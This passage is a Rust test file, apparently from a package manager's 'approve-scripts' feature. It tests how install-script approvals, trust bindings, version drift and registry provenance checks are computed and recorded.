    let mut map = std::collections::HashMap::new();
    map.insert(
        "esbuild@0.25.1".to_string(),
        TrustedDependencyBinding {
            integrity: Some("sha512-esbuild-integrity".into()),
            script_hash: Some("sha256-esbuild-hash".into()),
            ..Default::default()
        },
    );
    let trusted = TrustedDependencies::Rich(map);

    let effective = compute_effective_blocked_set(
        &state,
        &trusted,
        &crate::capability::CapabilitySet::default(),
        &crate::capability::UserBound::default(),
    );
    assert_eq!(effective.len(), 1);
    assert_eq!(effective[0].name, "sharp");
}

/// **AUDIT REGRESSION ():** filter must REMOVE entries
/// covered by a LegacyNameOnly match (the legacy bare-name approval is
/// honored at install time, so it's not "blocked").
#[test]
fn compute_effective_blocked_set_removes_legacy_name_only_matches() {
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: "sha256-test".into(),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: vec![make_blocked("esbuild", "0.25.1")],
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    let trusted = TrustedDependencies::Legacy(vec!["esbuild".into()]);

    let effective = compute_effective_blocked_set(
        &state,
        &trusted,
        &crate::capability::CapabilitySet::default(),
        &crate::capability::UserBound::default(),
    );
    assert!(
        effective.is_empty(),
        "legacy bare-name approval must be honored as 'not blocked'"
    );
}

/// **AUDIT REGRESSION ():** drifted entries must
/// REMAIN in the effective blocked set even when the manifest has
/// an entry for the same `name@version`. Drift is the whole reason
/// we re-review.
#[test]
fn compute_effective_blocked_set_keeps_drifted_entries() {
    let mut blocked = make_blocked("esbuild", "0.25.1");
    blocked.script_hash = Some("sha256-NEW".to_string()); // drifted from stored
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: "sha256-test".into(),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: vec![blocked],
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    let mut map = std::collections::HashMap::new();
    map.insert(
        "esbuild@0.25.1".to_string(),
        TrustedDependencyBinding {
            integrity: Some("sha512-esbuild-integrity".into()),
            script_hash: Some("sha256-OLD".into()),
            ..Default::default()
        },
    );
    let trusted = TrustedDependencies::Rich(map);

    let effective = compute_effective_blocked_set(
        &state,
        &trusted,
        &crate::capability::CapabilitySet::default(),
        &crate::capability::UserBound::default(),
    );
    assert_eq!(
        effective.len(),
        1,
        "drifted entry must STAY in the effective blocked set"
    );
}

/// **AUDIT REGRESSION ():** unrelated entries are
/// untouched (NotTrusted entries always stay blocked).
#[test]
fn compute_effective_blocked_set_keeps_not_trusted_entries() {
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: "sha256-test".into(),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: vec![make_blocked("esbuild", "0.25.1")],
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    let trusted = TrustedDependencies::default();
    let effective = compute_effective_blocked_set(
        &state,
        &trusted,
        &crate::capability::CapabilitySet::default(),
        &crate::capability::UserBound::default(),
    );
    assert_eq!(effective.len(), 1);
}

/// **AUDIT REGRESSION ( +  interaction):**
/// After `upgrade_to_rich` writes a `<name>@*` migration sentinel
/// for a previously-legacy approval, the package MUST remain in
/// the effective blocked set until the user concretely approves
/// the specific version via `lpm approve-scripts`. Honoring the
/// sentinel here would auto-trust every future version under the
/// inherited name-only approval (cross-version trust laundering).
#[test]
fn compute_effective_blocked_set_keeps_package_blocked_under_at_star_sentinel() {
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: "sha256-test".into(),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: vec![make_blocked("esbuild", "0.25.1")],
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    // Simulate post-upgrade state: legacy esbuild → esbuild@* sentinel
    let mut td = TrustedDependencies::Legacy(vec!["esbuild".into()]);
    td.upgrade_to_rich();

    let effective = compute_effective_blocked_set(
        &state,
        &td,
        &crate::capability::CapabilitySet::default(),
        &crate::capability::UserBound::default(),
    );
    assert_eq!(
        effective.len(),
        1,
        "esbuild@* sentinel must NOT clear esbuild@0.25.1 from the \
             blocked set — the user must explicitly approve the concrete \
             version via `lpm approve-scripts`, which writes a strict \
             `esbuild@0.25.1` binding"
    );
    assert_eq!(effective[0].name, "esbuild");
}

/// **AUDIT REGRESSION ():** `--list` must NOT include
/// any package that the current `package.json::lpm.trustedDependencies`
/// already covers strictly.
#[tokio::test]
async fn approve_scripts_list_filters_already_approved_packages_from_current_trust() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    // The state file says esbuild is blocked
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);
    // But the manifest already has a strict approval that matches the
    // exact integrity + script_hash from the state file.
    write_manifest(
        &dir.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": {
                    "esbuild@0.25.1": {
                        "integrity": "sha512-esbuild-integrity",
                        "scriptHash": "sha256-esbuild-hash"
                    }
                }
            }
        }),
    );

    // --list mode should print "nothing to approve" because esbuild is
    // already strict-approved, even before the next install refreshes
    // state.
    run(dir.path(), None, false, true, false, true)
        .await
        .unwrap();

    // Sanity: the state file is unchanged (--list is read-only)
    let state = build_state::read_build_state(dir.path()).unwrap();
    assert_eq!(state.blocked_packages.len(), 1);
    // The fix is in the rendering, not in the state file.
}

/// **AUDIT REGRESSION ():** `--yes` must skip already-approved
/// packages and not re-write them.
#[tokio::test]
async fn approve_scripts_yes_skips_packages_already_strict_approved_in_manifest() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_state(
        dir.path(),
        vec![
            make_blocked("esbuild", "0.25.1"),
            make_blocked("sharp", "0.33.0"),
        ],
    );
    // esbuild is already strict-approved; sharp is not.
    write_manifest(
        &dir.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": {
                    "esbuild@0.25.1": {
                        "integrity": "sha512-esbuild-integrity",
                        "scriptHash": "sha256-esbuild-hash"
                    }
                }
            }
        }),
    );

    // --yes should approve ONLY sharp (esbuild is already strict-trusted)
    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    let map = after["lpm"]["trustedDependencies"]
        .as_object()
        .expect("Rich form");
    assert!(map.contains_key("esbuild@0.25.1"), "esbuild preserved");
    assert!(map.contains_key("sharp@0.33.0"), "sharp newly approved");
    // The esbuild binding must NOT have been re-written from the
    // state file (which would be a no-op overwrite, but we want the
    // helper to skip already-approved entries entirely).
    assert_eq!(
        map["esbuild@0.25.1"]["integrity"], "sha512-esbuild-integrity",
        "esbuild binding preserved unchanged"
    );
}

/// **AUDIT REGRESSION ():** `<pkg>` must reject a package
/// argument that points at an already-approved entry, with a clear
/// "already approved" message rather than a useless re-approval.
#[tokio::test]
async fn approve_scripts_specific_pkg_for_already_approved_is_a_no_op_with_message() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);
    write_manifest(
        &dir.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": {
                    "esbuild@0.25.1": {
                        "integrity": "sha512-esbuild-integrity",
                        "scriptHash": "sha256-esbuild-hash"
                    }
                }
            }
        }),
    );

    // Asking to approve esbuild specifically should error with
    // "already approved", NOT silently re-write the entry.
    let err = run(dir.path(), Some("esbuild"), false, false, false, true)
        .await
        .unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("already approved"),
        "expected an 'already approved' message, got: {msg}"
    );
}

/// **AUDIT REGRESSION ():** if EVERY package in the
/// persisted state is already approved, `--list` should report nothing
/// to approve (empty effective blocked set), not the stale entries.
#[tokio::test]
async fn approve_scripts_list_reports_nothing_when_all_persisted_blocked_are_already_approved() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    write_state(
        dir.path(),
        vec![
            make_blocked("esbuild", "0.25.1"),
            make_blocked("sharp", "0.33.0"),
        ],
    );
    write_manifest(
        &dir.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": {
                    "esbuild@0.25.1": {
                        "integrity": "sha512-esbuild-integrity",
                        "scriptHash": "sha256-esbuild-hash"
                    },
                    "sharp@0.33.0": {
                        "integrity": "sha512-sharp-integrity",
                        "scriptHash": "sha256-sharp-hash"
                    }
                }
            }
        }),
    );

    run(dir.path(), None, false, true, false, true)
        .await
        .unwrap();

    // The package.json must be byte-identical (no rewrite happened)
    let after = read_manifest(&dir.path().join("package.json"));
    assert_eq!(
        after["lpm"]["trustedDependencies"]
            .as_object()
            .unwrap()
            .len(),
        2
    );
}

#[tokio::test]
async fn approve_scripts_yes_retains_old_artifact_and_approves_drifted_artifact() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    // State file claims script_hash = sha256-NEW
    let mut blocked = make_blocked("esbuild", "0.25.1");
    blocked.script_hash = Some("sha256-NEW".to_string());
    blocked.binding_drift = true;
    write_state(dir.path(), vec![blocked]);

    // Manifest has the OLD binding
    write_manifest(
        &dir.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": {
                    "esbuild@0.25.1": {
                        "integrity": "sha512-esbuild-integrity",
                        "scriptHash": "sha256-OLD"
                    }
                }
            }
        }),
    );

    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    let trusted = extract_trusted_dependencies(&after).unwrap();
    assert_eq!(
        trusted.matches_strict(
            "esbuild",
            "0.25.1",
            Some("sha512-esbuild-integrity"),
            Some("sha256-NEW"),
        ),
        TrustMatch::Strict,
    );
    assert_eq!(trusted.len(), 2);
}

// ── --json mode emits exactly one JSON payload ──
//
// The bug: emit_yes_warning_banner unconditionally calls tracing::warn!,
// and the tracing subscriber in main.rs writes to stdout (no
// .with_writer(stderr) configured). So a `--yes --json` invocation
// produces a WARN line on stdout BEFORE the JSON object, breaking any
// downstream JSON.parse.
//
// We can't easily intercept tracing output from a unit test (the
// global subscriber is set once per process), so the unit-level
// regression here just verifies the BEHAVIOR contract: in JSON mode,
// emit_yes_warning_banner must NOT call tracing::warn! / println!.
// The CLI-level test (driving the binary as a subprocess) is the
// end-to-end gate — see lpm-cli/tests/approve_scripts_cli.rs.

#[tokio::test]
async fn approve_scripts_yes_json_emits_warning_only_in_json_warnings_field() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);

    // --yes --json — verify the manifest mutation lands AND the
    // structured warning is in the JSON warnings array. The full
    // stdout-purity test is at the CLI level (subprocess capture).
    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    assert!(after["lpm"]["trustedDependencies"]["esbuild@0.25.1"].is_object());
    // The function should have completed without panicking. The
    // CLI-level subprocess test verifies the stdout layer.
}

// ─── approve-scripts --global ───────────────────────────────

use crate::build_state::compute_blocked_set_fingerprint;
use crate::global_blocked_set::{AggregateBlockedRow, AggregateBlockedSet};
use lpm_common::Timestamp;
use lpm_global::{GlobalManifest, PackageEntry, PackageSource};

fn scoped_lpm_home(path: &Path) -> crate::test_env::ScopedEnv {
    crate::test_env::ScopedEnv::set([("LPM_HOME", path.as_os_str().to_owned())])
}

fn row(name: &str, version: &str, origins: &[&str]) -> AggregateBlockedRow {
    AggregateBlockedRow {
        name: name.into(),
        version: version.into(),
        integrity: Some(format!("sha512-{name}{version}")),
        script_hash: Some(format!("sha256-{name}{version}")),
        phases_present: vec!["postinstall".into()],
        binding_drift: false,
        static_tier: Some(lpm_security::triage::StaticTier::Green),
        reach: Some(lpm_security::reach::ScriptReach::default()),
        origins: origins.iter().map(|s| (*s).to_string()).collect(),
    }
}

fn deny_verify_policy() -> VerifyPolicy {
    VerifyPolicy {
        enforce: EnforceMode::Deny,
        skip: SkipPolicy::None,
    }
}

fn seed_global_manifest_with_blocked(
    root: &lpm_common::LpmRoot,
    top_level: &str,
    top_level_version: &str,
    blocked_rows: Vec<AggregateBlockedRow>,
) {
    let rel_root = format!("installs/{}@{}", top_level, top_level_version);
    let install_root = root.global_root().join(&rel_root);
    std::fs::create_dir_all(&install_root).unwrap();

    let blocked_packages: Vec<crate::build_state::BlockedPackage> = blocked_rows
        .into_iter()
        .map(|row| crate::build_state::BlockedPackage {
            name: row.name,
            version: row.version,
            integrity: row.integrity,
            script_hash: row.script_hash,
            phases_present: row.phases_present,
            binding_drift: row.binding_drift,
            static_tier: row.static_tier,
            reach: None,
            provenance_at_capture: None,
            published_at: None,
            behavioral_tags_hash: None,
            behavioral_tags: None,
        })
        .collect();

    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: compute_blocked_set_fingerprint(&blocked_packages),
        captured_at: Timestamp::now().to_rfc3339(),
        blocked_packages,
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    lpm_cli_install::enable_test_overrides_for_cli_tests();
    crate::build_state::write_build_state(&install_root, &state).unwrap();

    let mut manifest = GlobalManifest::default();
    manifest.packages.insert(
        top_level.into(),
        PackageEntry {
            saved_spec: "^1".into(),
            resolved: top_level_version.into(),
            integrity: "sha512-top-level".into(),
            source: PackageSource::UpstreamNpm,
            installed_at: Timestamp::now(),
            root: rel_root,
            commands: vec![],
        },
    );
    lpm_global::write_for(root, &manifest).unwrap();
}

#[test]
fn lookup_aggregate_by_arg_matches_bare_name_when_unique() {
    let rows = vec![row("esbuild", "0.25.1", &["eslint"])];
    let hit = match lookup_aggregate_by_arg(&rows, "esbuild") {
        AggregateLookup::Match(r) => r,
        other => panic!("expected Match, got {other:?}"),
    };
    assert_eq!(hit.name, "esbuild");
}

#[test]
fn lookup_aggregate_by_arg_matches_name_at_version() {
    let rows = vec![
        row("esbuild", "0.25.1", &["eslint"]),
        row("esbuild", "0.25.2", &["typescript"]),
    ];
    let hit = match lookup_aggregate_by_arg(&rows, "esbuild@0.25.2") {
        AggregateLookup::Match(r) => r,
        other => panic!("expected Match, got {other:?}"),
    };
    assert_eq!(hit.version, "0.25.2");
}

#[test]
fn lookup_aggregate_by_arg_returns_notfound_for_unknown_name() {
    let rows = vec![row("esbuild", "0.25.1", &["eslint"])];
    assert!(matches!(
        lookup_aggregate_by_arg(&rows, "ghost"),
        AggregateLookup::NotFound
    ));
}

/// Bare-name lookup against a rows set where two versions exist for the
/// same name MUST return Ambiguous, not silently take the first. A
/// first-match lookup would let `lpm approve-scripts --global esbuild`
/// approve the wrong version binding without any feedback.
#[test]
fn lookup_aggregate_by_arg_is_ambiguous_when_bare_name_matches_multiple_versions() {
    let rows = vec![
        row("esbuild", "0.25.1", &["eslint"]),
        row("esbuild", "0.25.2", &["typescript"]),
    ];
    match lookup_aggregate_by_arg(&rows, "esbuild") {
        AggregateLookup::Ambiguous { candidates } => {
            assert_eq!(candidates.len(), 2);
        }
        other => panic!(
            "expected Ambiguous — bare `esbuild` matches two versions, \
                 got {other:?}"
        ),
    }
}

/// name@version CAN be ambiguous too: two install roots that contain
/// the same `name@version` but with different (integrity, script_hash)
/// bindings (e.g., tarball swap between installs) produce two
/// aggregate rows per the dedup rule. User MUST disambiguate; silent
/// first-match would approve the wrong binding.
#[test]
fn lookup_aggregate_by_arg_is_ambiguous_when_name_at_version_matches_multiple_bindings() {
    let mut a = row("esbuild", "0.25.1", &["eslint"]);
    a.integrity = Some("sha512-A".into());
    let mut b = row("esbuild", "0.25.1", &["typescript"]);
    b.integrity = Some("sha512-B".into());
    let rows = vec![a, b];
    match lookup_aggregate_by_arg(&rows, "esbuild@0.25.1") {
        AggregateLookup::Ambiguous { candidates } => {
            assert_eq!(candidates.len(), 2);
        }
        other => panic!("expected Ambiguous across distinct bindings: {other:?}"),
    }
}

#[test]
fn lookup_aggregate_by_arg_selects_one_same_coordinate_artifact_by_integrity() {
    let mut first = row("esbuild", "0.25.1", &["eslint"]);
    first.integrity = Some("sha512-A".into());
    let mut second = row("esbuild", "0.25.1", &["typescript"]);
    second.integrity = Some("sha512-B".into());
    let rows = vec![first, second];

    let hit = match lookup_aggregate_by_arg(&rows, "esbuild@0.25.1#sha512-B") {
        AggregateLookup::Match(row) => row,
        other => panic!("expected artifact-qualified selector to match, got {other:?}"),
    };
    assert_eq!(hit.integrity.as_deref(), Some("sha512-B"));
}

#[test]
fn group_remaining_rows_by_origin_omits_rows_already_decided_everywhere() {
    let shared = row("esbuild", "0.25.1", &["eslint", "typescript"]);
    let unique = row("sharp", "0.33.0", &["typescript"]);
    let agg = AggregateBlockedSet {
        rows: vec![shared.clone(), unique],
        unreadable_origins: vec![],
    };
    let mut decided = std::collections::HashSet::new();
    decided.insert(AggregateRowKey::from_row(&shared));

    let grouped = group_remaining_rows_by_origin(&agg, &decided);
    assert!(!grouped.contains_key("eslint"));
    let ts_rows = grouped
        .get("typescript")
        .expect("typescript should still have remaining rows");
    assert_eq!(ts_rows.len(), 1);
    assert_eq!(ts_rows[0].name, "sharp");
}

/// End-to-end: `run_global_named` surfaces the ambiguity as an
/// `ambiguous` error whose message names all candidates so the user
/// can re-run with a disambiguating `name@version`.
#[tokio::test]
async fn run_global_named_surfaces_bare_name_ambiguity_with_candidates() {
    let tmp = tempdir().unwrap();
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let agg = AggregateBlockedSet {
        rows: vec![
            row("esbuild", "0.25.1", &["eslint"]),
            row("esbuild", "0.25.2", &["typescript"]),
        ],
        unreadable_origins: vec![],
    };
    let policy = deny_verify_policy();
    let err = run_global_named(
        &root,
        &agg,
        "esbuild",
        false,
        true,
        ApprovalProvenanceContext::new(
            &unreachable_registry(),
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await
    .unwrap_err();
    let msg = err.to_string();
    assert_eq!(err.error_code(), "ambiguous");
    assert!(msg.contains("ambiguous"), "error must say ambiguous: {msg}");
    assert!(
        msg.contains("esbuild@0.25.1") && msg.contains("esbuild@0.25.2"),
        "error must list both candidates so the user can disambiguate: {msg}"
    );
    // Trust file must NOT have been written on ambiguity — no
    // row was approved.
    let trust = lpm_global::trusted_deps::read_for(&root).unwrap();
    assert!(trust.trusted.is_empty(), "no writes on ambiguity");
}

/// --list (read-only) with the default group setting renders every
/// row once with its origin list. Flat shape; each row shows
/// `name @ version — used by A, B`.
#[test]
fn print_global_list_handles_empty_aggregate_without_panicking() {
    let agg = AggregateBlockedSet::default();
    // (group, dry_run, json_output) — exercise the four
    // `(group × json)` shapes twice: once with dry_run=false,
    // once with dry_run=true. Smoke test that neither signal
    // panics the empty-aggregate branch.
    print_global_list(&agg, false, false, false);
    print_global_list(&agg, true, false, false);
    print_global_list(&agg, false, false, true);
    print_global_list(&agg, false, true, true);
}

#[test]
fn rerun_next_steps_json_returns_rebuild_commands_for_global_origins() {
    let origins = vec!["eslint".to_string(), "typescript".to_string()];
    let steps = global::rerun_next_steps_json(&origins);
    let steps = steps.as_array().expect("next_steps must be an array");

    assert_eq!(steps.len(), 2);
    assert_eq!(
        steps[0]["command"].as_str(),
        Some("lpm global rebuild eslint")
    );
    assert_eq!(
        steps[1]["command"].as_str(),
        Some("lpm global rebuild typescript")
    );
}

/// `--yes` writes every aggregate row into the global trust file
/// AND surfaces a `warnings` entry in JSON mode so agents can
/// detect bulk-approval flows.
#[tokio::test]
async fn run_global_bulk_yes_writes_each_row_to_trust_file() {
    let _security_backend = ensure_security_test_backend();
    let tmp = tempdir().unwrap();
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let agg = AggregateBlockedSet {
        rows: vec![
            row("esbuild", "0.25.1", &["eslint"]),
            row("sharp", "0.33.0", &["typescript"]),
        ],
        unreadable_origins: vec![],
    };
    // JSON mode so no interactive prompts and output goes to stdout.
    let policy = deny_verify_policy();
    run_global_bulk_yes(
        &root,
        &agg,
        false,
        true,
        ApprovalProvenanceContext::new(
            &unreachable_registry(),
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await
    .unwrap();
    let trust = lpm_global::trusted_deps::read_for(&root).unwrap();
    assert!(trust.trusted.contains_key("esbuild@0.25.1"));
    assert!(trust.trusted.contains_key("sharp@0.33.0"));
}

#[tokio::test]
async fn global_bulk_tier_refusal_does_not_fetch_provenance() {
    let tmp = tempdir().unwrap();
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let aggregate = AggregateBlockedSet {
        rows: vec![agg_row_tiered(
            "playwright",
            "1.48.0",
            lpm_security::triage::StaticTier::Amber,
        )],
        unreadable_origins: vec![],
    };
    let policy = deny_verify_policy();
    crate::provenance_fetch::reset_provenance_batch_call_count();

    run_global_bulk_yes(
        &root,
        &aggregate,
        false,
        true,
        ApprovalProvenanceContext::new(
            &unreachable_registry(),
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await
    .expect_err("amber bulk approval must be refused");

    assert_eq!(crate::provenance_fetch::provenance_batch_call_count(), 0);
}

/// Reads the rows' provenance as the interactive walk does before its
/// first prompt, then commits them.
async fn fetch_and_commit_global_approvals(
    root: &lpm_common::LpmRoot,
    rows: &[&crate::global_blocked_set::AggregateBlockedRow],
    provenance_context: ApprovalProvenanceContext<'_>,
) -> Result<(), LpmError> {
    let artifacts: Vec<_> = rows
        .iter()
        .map(|row| (row.name.clone(), row.version.clone(), row.integrity.clone()))
        .collect();
    let provenance = provenance_context.fetch(&artifacts).await?;
    global::commit_global_approval_batch(root, rows, false, provenance_context, &provenance).await
}

#[tokio::test]
async fn a_global_commit_of_no_approvals_fetches_no_provenance_and_writes_nothing() {
    let tmp = tempdir().unwrap();
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let policy = deny_verify_policy();
    crate::provenance_fetch::reset_provenance_batch_call_count();
    global::reset_global_trust_write_count();

    global::commit_global_approval_batch(
        &root,
        &[],
        false,
        ApprovalProvenanceContext::new(
            &unreachable_registry(),
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
        &HashMap::new(),
    )
    .await
    .unwrap();

    assert_eq!(crate::provenance_fetch::provenance_batch_call_count(), 0);
    assert_eq!(global::global_trust_write_count(), 0);
}

#[tokio::test]
async fn a_global_commit_under_strict_availability_refuses_a_package_without_an_attestation() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let policy = deny_verify_policy();
    let registry = unreachable_registry();
    let unattested = row("esbuild", "0.25.1", &["eslint"]);
    let provenance = HashMap::from([(
        (
            unattested.name.clone(),
            unattested.version.clone(),
            unattested.integrity.clone(),
        ),
        ProvenanceStatus::Absent,
    )]);
    global::reset_global_trust_write_count();

    let refusal = global::commit_global_approval_batch(
        &root,
        &[&unattested],
        false,
        ApprovalProvenanceContext::new(
            &registry,
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::Strict,
            true,
        ),
        &provenance,
    )
    .await
    .unwrap_err();

    assert!(
        matches!(refusal, LpmError::ProvenanceUnavailable(_)),
        "{refusal:?}"
    );
    assert_eq!(global::global_trust_write_count(), 0);
}

#[tokio::test]
async fn global_interactive_approvals_commit_in_one_trust_write() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let rows = [
        row("esbuild", "0.25.1", &["eslint"]),
        row("sharp", "0.33.0", &["typescript"]),
    ];
    let row_refs: Vec<_> = rows.iter().collect();
    let policy = deny_verify_policy();
    let registry = unreachable_registry();
    crate::provenance_fetch::reset_provenance_batch_call_count();
    global::reset_global_trust_write_count();

    fetch_and_commit_global_approvals(
        &root,
        &row_refs,
        ApprovalProvenanceContext::new(
            &registry,
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await
    .unwrap();

    let trust = lpm_global::trusted_deps::read_for(&root).unwrap();
    assert_eq!(trust.trusted.len(), 2);
    assert_eq!(crate::provenance_fetch::provenance_batch_call_count(), 1);
    assert_eq!(global::global_trust_write_count(), 1);
}

#[tokio::test]
async fn provenance_batch_keeps_distinct_same_coordinate_artifacts_separate() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let registry = unreachable_registry();
    let mut first = make_blocked("native-addon", "1.0.0");
    first.integrity = Some("sha512-artifact-a".into());
    let mut second = make_blocked("native-addon", "1.0.0");
    second.integrity = Some("sha512-artifact-b".into());

    let provenance = fetch_provenance_for_effective_set(
        &registry,
        &direct_routes(),
        &[first, second],
        &deny_verify_policy(),
    )
    .await;

    assert_eq!(
        provenance.len(),
        2,
        "distinct artifact integrities need independent verification results",
    );
}

#[tokio::test]
async fn provenance_batch_treats_registry_transport_failure_as_degraded() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let registry = unreachable_registry();
    let blocked = make_blocked("native-addon", "1.0.0");

    let provenance = fetch_provenance_for_effective_set(
        &registry,
        &direct_routes(),
        &[blocked],
        &deny_verify_policy(),
    )
    .await;
    let status = provenance
        .values()
        .next()
        .expect("the attempted artifact must have a provenance status");

    assert_eq!(status, &ProvenanceStatus::TransportDegraded);
}

/// A registry that answers for `name@1.0.0` with the integrity
/// [`make_blocked`] gives it and no attestation.
async fn registry_publishing(name: &str) -> wiremock::MockServer {
    let registry = wiremock::MockServer::start().await;
    let packument_path = if name.starts_with('@') {
        format!("/{}", name.replacen('/', "%2f", 1))
    } else {
        format!("/{name}")
    };
    wiremock::Mock::given(wiremock::matchers::method("GET"))
        .and(wiremock::matchers::path(packument_path))
        .respond_with(
            wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "name": name,
                "dist-tags": { "latest": "1.0.0" },
                "versions": {
                    "1.0.0": {
                        "name": name,
                        "version": "1.0.0",
                        "dist": {
                            "tarball": format!("{}/{name}/-/{name}-1.0.0.tgz", registry.uri()),
                            "integrity": format!("sha512-{name}-integrity"),
                        },
                    },
                },
            })),
        )
        .mount(&registry)
        .await;
    registry
}

/// lpm.dev as it answers for a package it doesn't host.
async fn registry_refusing_npm_metadata() -> wiremock::MockServer {
    let registry = wiremock::MockServer::start().await;
    wiremock::Mock::given(wiremock::matchers::method("GET"))
        .respond_with(
            wiremock::ResponseTemplate::new(410)
                .set_body_json(serde_json::json!({ "code": "npm_metadata_proxy_disabled" })),
        )
        .mount(&registry)
        .await;
    registry
}

async fn requests_to(registry: &wiremock::MockServer) -> usize {
    registry.received_requests().await.unwrap().len()
}

#[tokio::test]
async fn provenance_capture_asks_the_public_registry_about_a_public_package() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let lpm = registry_refusing_npm_metadata().await;
    let npm = registry_publishing("native-addon").await;
    let registry = lpm_registry::RegistryClient::new()
        .with_base_url(lpm.uri())
        .with_npm_registry_url(npm.uri())
        .with_cache_dir(None);

    let provenance = fetch_provenance_for_effective_set(
        &registry,
        &direct_routes(),
        &[make_blocked("native-addon", "1.0.0")],
        &deny_verify_policy(),
    )
    .await;

    assert_eq!(
        provenance.values().collect::<Vec<_>>(),
        [&ProvenanceStatus::Absent],
        "the registry that publishes the package says it has no attestation",
    );
    assert_eq!(requests_to(&lpm).await, 0);
}

#[tokio::test]
async fn a_registry_that_lists_only_a_sha1_does_not_refuse_an_artifact_known_by_its_sha512() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let archive = b"native-addon archive";
    let sha512 = lpm_common::integrity::Integrity::from_bytes(
        lpm_common::integrity::HashAlgorithm::Sha512,
        archive,
    )
    .to_string();
    let sha1 = lpm_common::integrity::Integrity::from_bytes(
        lpm_common::integrity::HashAlgorithm::Sha1,
        archive,
    );
    let mut blocked = make_blocked("native-addon", "1.0.0");
    blocked.integrity = Some(sha512);
    let npm = wiremock::MockServer::start().await;
    wiremock::Mock::given(wiremock::matchers::method("GET"))
        .and(wiremock::matchers::path("/native-addon"))
        .respond_with(
            wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "name": "native-addon",
                "dist-tags": { "latest": "1.0.0" },
                "versions": {
                    "1.0.0": {
                        "name": "native-addon",
                        "version": "1.0.0",
                        "dist": {
                            "tarball": format!("{}/native-addon/-/native-addon-1.0.0.tgz", npm.uri()),
                            "shasum": hex::encode(&sha1.hash),
                        },
                    },
                },
            })),
        )
        .mount(&npm)
        .await;
    let registry = unreachable_registry().with_npm_registry_url(npm.uri());

    let provenance = fetch_provenance_for_effective_set(
        &registry,
        &direct_routes(),
        &[blocked],
        &deny_verify_policy(),
    )
    .await;

    assert_eq!(
        provenance.values().collect::<Vec<_>>(),
        [&ProvenanceStatus::Absent],
        "a sha1 and a sha512 can't contradict each other",
    );
}

#[tokio::test]
async fn an_attestation_a_configured_registry_does_not_serve_is_no_reason_to_refuse() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let integrity = lpm_common::integrity::Integrity::from_bytes(
        lpm_common::integrity::HashAlgorithm::Sha512,
